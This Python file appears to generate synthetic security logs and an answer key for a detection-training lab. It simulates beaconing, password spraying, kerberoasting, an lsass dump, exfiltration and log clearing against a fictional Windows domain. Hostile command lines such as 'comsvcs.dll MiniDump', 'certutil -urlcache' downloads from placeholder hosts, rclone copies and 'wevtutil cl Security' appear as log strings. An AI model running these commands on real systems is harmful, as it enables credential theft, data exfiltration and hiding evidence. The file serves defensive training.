"""Log generator for scenario mystery (see README.org, which holds the spoilers).

The company of the beaconing scenario with a Windows domain next to it, on 10.40.0.0/16. Each
run picks its own attacks from TECHNIQUES: none, one or up to MAX_ATTACKS, unrelated to each
other, each from another workstation and at another moment. It also picks a few harmless things
that look like them (LOOKALIKES). The background comes from the generators of beaconing and
win-lateral, with other names and addresses.

A technique is a function that adds its events through a Scene. What it adds is labelled with
its name, so a rule can be scored on it. Techniques vary inside too: tools, names and pace.
"""
import importlib.util
import os
import random
from types import SimpleNamespace

MAX_ATTACKS = 6
SRC = "lab-mys-"
DC, FS = "DC01", "FS01"
SYS32 = "C:\\Windows\\System32\\"
POWERSHELL = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
CMD, RUNDLL = SYS32 + "cmd.exe", SYS32 + "rundll32.exe"
SERVICES = ["svc-sql", "svc-web", "svc-crm", "svc-print", "svc-backup", "svc-report", "svc-scan", "svc-hr"]


def _module(name):
    """A private copy of another scenario's generator: next to this file in the lab (default.nix),
    in its own folder here."""
    here = os.path.dirname(os.path.realpath(__file__))
    path = os.path.join(here, name + ".py")
    if not os.path.exists(path):
        path = os.path.join(here, "..", name, "gen.py")
    spec = importlib.util.spec_from_file_location("mystery_" + name.replace("-", "_"), path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


# The same company on other addresses, with this scenario's log sources.
web, win = _module("beaconing"), _module("win-lateral")
web.PROXY_IP, web.RESOLVER, web.PRINTER_IP = "10.40.0.5", "10.40.0.2", "10.40.2.20"
web.SRC_PROXY, web.SRC_DNS, web.SRC_FLOW, web.SRC_SYSMON = (SRC + s for s in ("proxy", "dns", "flow", "sysmon"))
web.CLIENTS = {ip.replace("10.30.", "10.40."): who for ip, who in web.CLIENTS.items()}
web.HOSTS = web.CLIENTS | {web.PRINTER_IP: ("PRN-01", "-")}
CLIENTS = web.CLIENTS
win.SECURITY, win.SYSMON, win.SYSTEM = SRC + "security", SRC + "sysmon", SRC + "system"
win.WS_USER = dict(CLIENTS.values())
ADMIN_IP = next(ip for ip, (_, user) in CLIENTS.items() if user == "jreyes")
win.IP = {DC: "10.40.0.10", FS: "10.40.0.20", "BACKUP01": "10.40.0.50"} | {
    name: ip for ip, (name, _) in CLIENTS.items()} | {"WS05": ADMIN_IP}  # its name in win-lateral
IP = win.IP


class Scene:
    """One attack or lookalike: where, who and when, and short ways to log it."""

    def __init__(self, world, log, rng, ip, start):
        self.w, self.log, self.rng, self.ip, self.t = world, log, rng, ip, start
        self.ws, self.user = CLIENTS[ip]
        self.home = f"C:\\Users\\{self.user}\\"

    def run(self, t, image, cmd, parent=CMD, host=None, user=None):
        """A process start, in the Security log and in Sysmon."""
        self.log.proc(t, host or self.ws, user or self.user, image, cmd, parent)

    def domain(self, *patterns):
        """A new domain with an address nothing else has."""
        rng, words = self.rng, ["sync", "update", "metrics", "portal", "assets", "report", "mail", "cloud", "node", "time"]
        name = rng.choice(patterns).format(a=rng.choice(words), b=rng.choice(words), x="%06x" % rng.getrandbits(24))
        self.w.addresses[name] = self.address()
        return name

    def address(self):
        used = set(self.w.addresses.values()) | {
            web.ip_of(h) for h in web.POLLED + [h for s in web.SITES for h in [s[0]] + s[3]]}
        return self.rng.choice([a for net in ("198.51.100", "203.0.113", "192.0.2") for n in range(1, 255)
                                if (a := f"{net}.{n}") not in used])

    def exe(self):
        return self.rng.choice(["helper", "syncsvc", "viewer", "agent32", "updater", "notify", "launcher"]) + ".exe"


# Techniques -----------------------------------------------------------------------------


def web_beacon(s):
    """A script calls home over the proxy on a steady timer."""
    rng, host = s.rng, s.domain("{a}-{b}-{x}.example", "{a}{x}.example")
    uri = rng.choice(["/gate.php", "/ping", "/api/task", "/index2.html"]) + f"?id={rng.getrandbits(32):08x}"
    ua = rng.choice([web.UA_OLD, "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.4291", "-"])
    s.run(s.t, POWERSHELL, "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA",
          rng.choice([web.OFFICE + "WINWORD.EXE", web.OFFICE + "EXCEL.EXE", SYS32 + "wscript.exe"]))
    size = rng.randint(12, 90)
    s.w.periodic(s.ip, s.t + 5, rng.randint(20, 240), rng.choice([0.0, 0.05, 0.1]), lambda t: s.w.req(
        t, s.ip, host, "GET", uri, ua, rng.randint(280, 330), size, proc=POWERSHELL, ttl=60))


def jittered_beacon(s):
    """A program in the user's profile calls home at uneven intervals and looks like a browser."""
    rng, host = s.rng, s.domain("{a}.{b}-{x}.example", "{a}.{b}{a}.example")
    image = s.home + "AppData\\Roaming\\" + s.exe()
    s.run(s.t, image, image + " --silent", "C:\\Windows\\explorer.exe")
    s.w.periodic(s.ip, s.t + 5, rng.randint(60, 400), rng.uniform(0.25, 0.5), lambda t: s.w.req(
        t, s.ip, host, rng.choice(["GET", "GET", "GET", "POST"]), f"/v1/{rng.getrandbits(32):08x}", web.UA_CHROME,
        rng.randint(400, 6000), rng.randint(200, 3000), proc=image, cat="technology"))


def cdn_beacon(s):
    """Hides in the browser and behind a cloud-storage name the proxy does not inspect."""
    rng = s.rng
    host = s.domain("d{x}{x}.cloudfront.net", "st{x}.blob.core.windows.net", "e{x}.azureedge.net")
    s.w.sysmon(s.t, s.ip, 8, SourceImage=s.home + "Downloads\\" + s.exe(), TargetImage=web.CHROME,
               StartFunction="LoadLibraryA")
    s.w.periodic(s.ip, s.t + 40, rng.randint(240, 540), 0.5, lambda t: s.w.req(
        t, s.ip, host, "CONNECT", "-", web.UA_CHROME, rng.lognormvariate(8.8, 1.1), rng.lognormvariate(9.2, 1.3),
        cat="cloud-storage", ttl=60))


def direct_tls(s):
    """Goes around the proxy, straight to an address."""
    rng, dst = s.rng, s.address()
    s.w.addresses[dst] = dst
    dll = s.home + "AppData\\Local\\Temp\\" + rng.choice(["cache", "thumbs", "wincfg"]) + ".dll"
    s.run(s.t, RUNDLL, f"rundll32.exe {dll},{rng.choice(['Start', 'Run', 'Init'])}", web.OFFICE + "OUTLOOK.EXE")
    port = rng.choice([443, 443, 8443])
    s.w.periodic(s.ip, s.t + 3, rng.randint(60, 300), 0.4, lambda t: s.w.req(
        t, s.ip, dst, "-", "-", "-", rng.randint(700, 1100), rng.randint(1200, 2500), proc=RUNDLL, via="direct",
        dns=False, port=port, dst=dst))


def dns_tunnel(s):
    """Data in the names of DNS queries."""
    rng, zone = s.rng, s.domain("{a}-{b}.example", "{a}{x}.example")
    kind, length = rng.choice(["TXT", "TXT", "CNAME"]), rng.randint(20, 48)

    def ask(t):
        label = "".join(rng.choice("0123456789abcdef") for _ in range(length))
        s.w.emit(t, web.SRC_DNS, {"client": s.ip, "resolver": web.RESOLVER, "qname": f"{label}.{zone}", "qtype": kind,
                                  "rcode": "NOERROR", "answer": "txt:" + "x" * rng.randint(40, 120), "ttl": 0})
    s.w.periodic(s.ip, s.t, rng.randint(15, 200), 0.3, ask)


def spray(s):
    """One password on many accounts."""
    rng = s.rng
    accounts = [u for _, u in CLIENTS.values()] + SERVICES[:4] + ["adm-jreyes"]
    rng.shuffle(accounts)
    pace, hit, t = rng.uniform(2, 45), rng.choice([None, *accounts]), s.t
    for user in accounts:
        if user == hit:
            s.log.logon(t, DC, user, 3, s.ip, pkg="NTLM")
        else:
            s.log.failed(t, DC, user, 3, s.ip)
        t += pace * rng.uniform(0.8, 1.2)


def guessing(s):
    """Many passwords on one account, until one works."""
    rng, user, t = s.rng, s.rng.choice(SERVICES + ["adm-jreyes"]), s.t
    for _ in range(rng.randint(20, 80)):
        s.log.failed(t, FS, user, 3, s.ip)
        t += rng.uniform(1, 8)
    s.log.logon(t, FS, user, 3, s.ip, pkg="NTLM")


def remote_service(s):
    """Runs commands on the file server through a new service."""
    rng, t = s.rng, s.t
    name = "".join(rng.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(8))
    exe = f"C:\\Windows\\{name}.exe"
    s.log.sysmon(t - 0.5, s.ws, 3, Image="System", SourceIp=s.ip, DestinationIp=IP[FS], DestinationPort="445")
    s.log.logon(t, FS, "svc-backup", 3, s.ip, pkg="NTLM")
    s.log.sec(t + 0.3, FS, 5140, SubjectUserName="svc-backup", ShareName="\\\\*\\ADMIN$", IpAddress=s.ip)
    s.log.system(t + 1, FS, 7045, ServiceName=name, ServiceFileName=f"%SystemRoot%\\{name}.exe",
                 ServiceType="user mode service", StartType="demand start", AccountName="LocalSystem")
    s.run(t + 2, exe, exe, SYS32 + "services.exe", FS, "SYSTEM")
    s.run(t + 4, CMD, "cmd.exe /c " + rng.choice(["whoami /all", "hostname", "net user", "dir C:\\Shares"]), exe, FS, "SYSTEM")


def lsass_dump(s):
    """Copies the memory of lsass, which holds credentials."""
    rng, out = s.rng, "C:\\Windows\\Temp\\" + s.rng.choice(["d", "x1", "debug", "report"]) + ".dmp"
    image, cmd = rng.choice([
        (RUNDLL, f"rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump {rng.randint(600, 900)} {out} full"),
        ("C:\\Users\\Public\\procdump64.exe", f"procdump64.exe -accepteula -ma lsass.exe {out}"),
        (s.home + "Downloads\\" + s.exe(), f"-p lsass -o {out}")])
    s.run(s.t, image, cmd)
    s.log.sysmon(s.t + 0.4, s.ws, 10, SourceImage=image, TargetImage=SYS32 + "lsass.exe",
                 GrantedAccess=rng.choice(["0x1fffff", "0x1410", "0x1010"]))
    s.log.sysmon(s.t + 1.2, s.ws, 11, Image=image, TargetFilename=out)


def kerberoast(s):
    """Asks for tickets of service accounts, to crack their passwords elsewhere."""
    rng, t = s.rng, s.t
    for name in rng.sample(SERVICES, rng.randint(5, len(SERVICES))):
        ticket(s.log, t, s.user, name, s.ip, "0x17")
        t += rng.uniform(0.1, 20)


def scheduled_task(s):
    """Starts a script again and again through a scheduled task."""
    rng = s.rng
    name = rng.choice(["OneDrive Sync Helper", "Office Telemetry", "EdgeUpdateCheck", "Printer Status"])
    script = rng.choice(["C:\\Users\\Public\\", s.home + "AppData\\Local\\Temp\\"]) + rng.choice(["a.ps1", "sync.ps1", "run.vbs"])
    what = f"powershell.exe -w hidden -File {script}" if script.endswith("ps1") else f"wscript.exe {script}"
    s.run(s.t, SYS32 + "schtasks.exe",
          f'schtasks /create /tn "{name}" /tr "{what}" /sc {rng.choice(["minute /mo 15", "onlogon", "hourly"])}')
    s.log.sec(s.t + 0.2, s.ws, 4698, SubjectUserName=s.user, TaskName="\\" + name, TaskContent=what)


def new_admin(s):
    """A new account that becomes domain admin, made from a machine admins do not use."""
    rng, t = s.rng, s.t
    name = rng.choice(["svc-sync", "svc-monitor", "helpdesk2", "adm-temp", "tservice"])
    s.log.logon(t, DC, "adm-jreyes", 3, s.ip, pkg="NTLM")
    s.log.sec(t + 20, DC, 4720, SubjectUserName="adm-jreyes", TargetUserName=name)
    s.log.sec(t + 23, DC, 4724, SubjectUserName="adm-jreyes", TargetUserName=name)
    s.log.sec(t + rng.uniform(26, 300), DC, 4728, SubjectUserName="adm-jreyes", MemberName="CN=" + name,
              TargetUserName="Domain Admins")


def exfiltration(s):
    """Uploads a lot of data to cloud storage."""
    rng, t = s.rng, s.t
    host = s.domain("{a}-{x}.s3.amazonaws.com", "g.api.{a}drop.example", "st{x}.blob.core.windows.net")
    image = rng.choice(["C:\\Users\\Public\\rclone.exe", s.home + "Downloads\\" + s.exe()])
    s.run(t, image, f"{image} copy \\\\FS01\\Shared remote:{rng.choice(['backup', 'x', 'data'])} --transfers 4")
    for _ in range(rng.randint(8, 30)):
        t += rng.uniform(5, 40)
        s.w.req(t, s.ip, host, "CONNECT", "-", web.UA_CHROME if rng.random() < 0.5 else "rclone/v1.65.0",
                rng.randint(8_000_000, 60_000_000), rng.randint(2000, 9000), proc=image, cat="cloud-storage")


def download(s):
    """Fetches a program with a tool that comes with Windows."""
    rng, host = s.rng, s.domain("{a}-{b}-{x}.example", "cdn.{a}{b}.example")
    name, out = s.exe(), "C:\\Users\\Public\\"
    url = f"https://{host}/{name}"
    image, cmd, ua = rng.choice([
        (SYS32 + "certutil.exe", f"certutil.exe -urlcache -split -f {url} {out}{name}", "CertUtil URL Agent"),
        (SYS32 + "bitsadmin.exe", f"bitsadmin /transfer job1 {url} {out}{name}", "Microsoft BITS/7.8"),
        (SYS32 + "curl.exe", f"curl.exe -s -o {out}{name} {url}", "curl/8.7.1")])
    s.run(s.t, image, cmd)
    s.w.req(s.t + 0.5, s.ip, host, "GET", "/" + name, ua, 310, rng.randint(90_000, 4_000_000), proc=image)
    s.log.sysmon(s.t + 2, s.ws, 11, Image=image, TargetFilename=out + name)


def clear_log(s):
    """Empties the Security log to hide what came before."""
    image, cmd = s.rng.choice([(SYS32 + "wevtutil.exe", "wevtutil.exe cl Security"),
                               (POWERSHELL, "powershell.exe Clear-EventLog -LogName Security")])
    s.run(s.t, image, cmd)
    s.log.sec(s.t + 0.6, s.ws, 1102, SubjectUserName=s.user)


def discovery(s):
    """Looks around in the domain, right after getting in."""
    rng, t = s.rng, s.t
    for exe, args in rng.sample([
            ("whoami.exe", "/all"), ("net.exe", 'group "Domain Admins" /domain'), ("net.exe", "user /domain"),
            ("nltest.exe", "/domain_trusts"), ("net.exe", "view /domain"), ("systeminfo.exe", ""),
            ("quser.exe", ""), ("nltest.exe", "/dclist:corp.lab")], rng.randint(5, 8)):
        s.run(t, SYS32 + exe, f"{exe} {args}".strip())
        t += rng.uniform(2, 25)


# Function: (what it is, ATT&CK ids that count as right, the best one first). Looked up on
# attack.mitre.org on 2026-12-28; clearing logs was T1070.001 until it became T1685.005.
TECHNIQUES = {
    web_beacon: ("Beacon over the proxy from a script", ["T1071.001", "T1071", "T1059.001"]),
    jittered_beacon: ("Beacon with uneven intervals from a program in the profile", ["T1071.001", "T1071"]),
    cdn_beacon: ("Beacon inside the browser to cloud storage", ["T1071.001", "T1071", "T1102", "T1055.001", "T1055"]),
    direct_tls: ("Connection around the proxy, straight to an address",
                 ["T1573.002", "T1573", "T1071.001", "T1071", "T1095", "T1218.011"]),
    dns_tunnel: ("DNS tunnel", ["T1071.004", "T1071", "T1572"]),
    spray: ("Password spraying", ["T1110.003", "T1110"]),
    guessing: ("Password guessing on one account", ["T1110.001", "T1110"]),
    remote_service: ("Remote execution through a new service", ["T1569.002", "T1569", "T1021.002", "T1543.003"]),
    lsass_dump: ("Credentials from the memory of lsass", ["T1003.001", "T1003"]),
    kerberoast: ("Kerberoasting", ["T1558.003", "T1558"]),
    scheduled_task: ("Persistence with a scheduled task", ["T1053.005", "T1053"]),
    new_admin: ("New domain admin", ["T1136.002", "T1136", "T1098.007", "T1098"]),
    exfiltration: ("Upload of a lot of data to cloud storage", ["T1567.002", "T1567"]),
    download: ("Download with a Windows tool", ["T1105"]),
    clear_log: ("Security log cleared", ["T1685.005", "T1685", "T1070.001", "T1070"]),
    discovery: ("Discovery in the domain", ["T1087.002", "T1087", "T1069.002", "T1069", "T1482", "T1033"]),
}
ATTACKS = {f.__name__: f"{title} ({ids[0]})" for f, (title, ids) in TECHNIQUES.items()}


# Harmless, but close to one of the above ------------------------------------------------


def ticket(log, t, user, service, ip, encryption):
    log.sec(t, DC, 4769, TargetUserName=user, ServiceName=service, IpAddress=ip, TicketEncryptionType=encryption, Status="0x0")


def stale_password(s):
    """A program keeps trying an old password of the user."""
    for i in range(s.rng.randint(5, 9)):
        s.log.failed(s.t + 30 * i, FS, s.user, 3, s.ip)


def new_colleague(s):
    """The real admin makes an ordinary account, from the usual machine."""
    s.log.sec(s.t, DC, 4720, SubjectUserName="adm-jreyes", TargetUserName="lmaes")
    s.log.sec(s.t + 4, DC, 4724, SubjectUserName="adm-jreyes", TargetUserName="lmaes")
    s.log.sec(s.t + 9, DC, 4728, SubjectUserName="adm-jreyes", MemberName="CN=lmaes", TargetUserName="Sales")


def big_upload(s):
    """A few large files to the company's own SharePoint."""
    for i in range(s.rng.randint(3, 8)):
        s.w.req(s.t + 20 * i, s.ip, "sharepoint.corp.lab", "POST", "/upload", web.UA_CHROME,
                s.rng.randint(8_000_000, 50_000_000), 900, cat="intranet")


def management_task(s):
    """The management agent makes a scheduled task."""
    s.run(s.t, SYS32 + "schtasks.exe", 'schtasks /create /tn "AcmeRMM\\Inventory" /tr '
          '"powershell.exe -File C:\\ProgramData\\AcmeRMM\\inventory.ps1" /sc daily', "C:\\Program Files\\AcmeRMM\\agent.exe",
          user="SYSTEM")
    s.log.sec(s.t + 0.2, s.ws, 4698, SubjectUserName="SYSTEM", TaskName="\\AcmeRMM\\Inventory",
              TaskContent="powershell.exe -File C:\\ProgramData\\AcmeRMM\\inventory.ps1")


def old_printer_service(s):
    """An old service that still uses weak ticket encryption."""
    for t in win.times(s.rng, s.w.start, s.w.end, 5400):
        ticket(s.log, t, s.user, "svc-print", s.ip, "0x17")


def helpdesk(s):
    """Someone checks a machine by hand."""
    for i, (exe, args) in enumerate([("ipconfig.exe", "/all"), ("whoami.exe", ""), ("systeminfo.exe", "")]):
        s.run(s.t + 15 * i, SYS32 + exe, f"{exe} {args}".strip())


LOOKALIKES = [stale_password, new_colleague, big_upload, management_task, old_printer_service, helpdesk]


# A run ----------------------------------------------------------------------------------


def details(seed):
    rng = random.Random(f"mystery:{seed}")
    count = rng.choices(range(MAX_ATTACKS + 1), [1, 2, 3, 3, 3, 2, 1])[0]
    # Every attack from a workstation of its own, so an answer can't fit two of them.
    ips = rng.sample(sorted(CLIENTS), count + 2)
    picked = rng.sample(list(TECHNIQUES), count)
    if new_admin in picked and ips[picked.index(new_admin)] == ADMIN_IP:
        # From the admin's own machine it would be ordinary work. Swap with a harmless one.
        i = picked.index(new_admin)
        ips[i], ips[count] = ips[count], ips[i]
    return SimpleNamespace(
        rmm=sorted(ips[count:]),
        # From half an hour after the first log line until half an hour into the live phase.
        attacks=sorted(((f, ip, float(rng.randint(-27000, 1800))) for f, ip in
                        zip(picked, ips)), key=lambda a: a[2]),
        lookalikes=[(f, rng.choice(sorted(CLIENTS)), float(rng.randint(-27000, 1800)))
                    for f in rng.sample(LOOKALIKES, rng.randint(2, len(LOOKALIKES)))],
        addresses=dict)  # filled in by Scene


def answers(d):
    """The right rows for each check in answers.json."""
    def host(ip):
        name = CLIENTS[ip][0]
        return [name, name.replace("-", ""), f"{name}.{web.DOMAIN}", ip]
    return [[[host(ip), TECHNIQUES[f][1]] for f, ip, _ in d.attacks], [[[str(len(d.attacks))]]]]


def generate(rng, history_s, live_s, d):
    start, end = -float(history_s), float(live_s)
    world, log = web.World(rng, start, end, d), win.Log()
    web.background(world, {ip: world.activity() for ip in CLIENTS})
    win.baseline(rng, log, start, end)
    win.benign_extras(log, start)
    for ip, (_, user) in CLIENTS.items():
        for t in win.times(rng, start, end, 1800):
            ticket(log, t, user, rng.choice(["FS01$", "DC01$", "svc-web"]), ip, "0x12")
    for t in win.times(rng, start, end, 1200):  # the virus scanner looks at lsass too
        log.sysmon(t, rng.choice(list(CLIENTS.values()))[0], 10, SourceImage="C:\\Program Files\\Windows Defender\\MsMpEng.exe",
                   TargetImage=SYS32 + "lsass.exe", GrantedAccess="0x1000")

    for f, ip, t in d.lookalikes:
        f(Scene(world, log, rng, ADMIN_IP if f is new_colleague else ip, t))
    for f, ip, t in d.attacks:
        parts = (world.reqs, world.out, log.events)
        before = [len(p) for p in parts]
        f(Scene(world, log, rng, ip, t))
        for part, n in zip(parts, before):
            for e in part[n:]:
                e["attack"] = f.__name__
    world.derive()

    key = {
        "scenario": "mystery",
        "note": "starts_s: seconds relative to the moment the lab started; negative = before.",
        "attacks": [{"what": ATTACKS[f.__name__], "how": f.__doc__, "host": CLIENTS[ip][0], "user": CLIENTS[ip][1],
                     "starts_s": int(t)} for f, ip, t in d.attacks],
        "harmless": [{"what": f.__doc__, "host": CLIENTS[ADMIN_IP if f is new_colleague else ip][0], "starts_s": int(t)}
                     for f, ip, t in d.lookalikes],
        "management_agent_on": [CLIENTS[ip][0] for ip in d.rmm],
    }
    return world.out + log.events, key
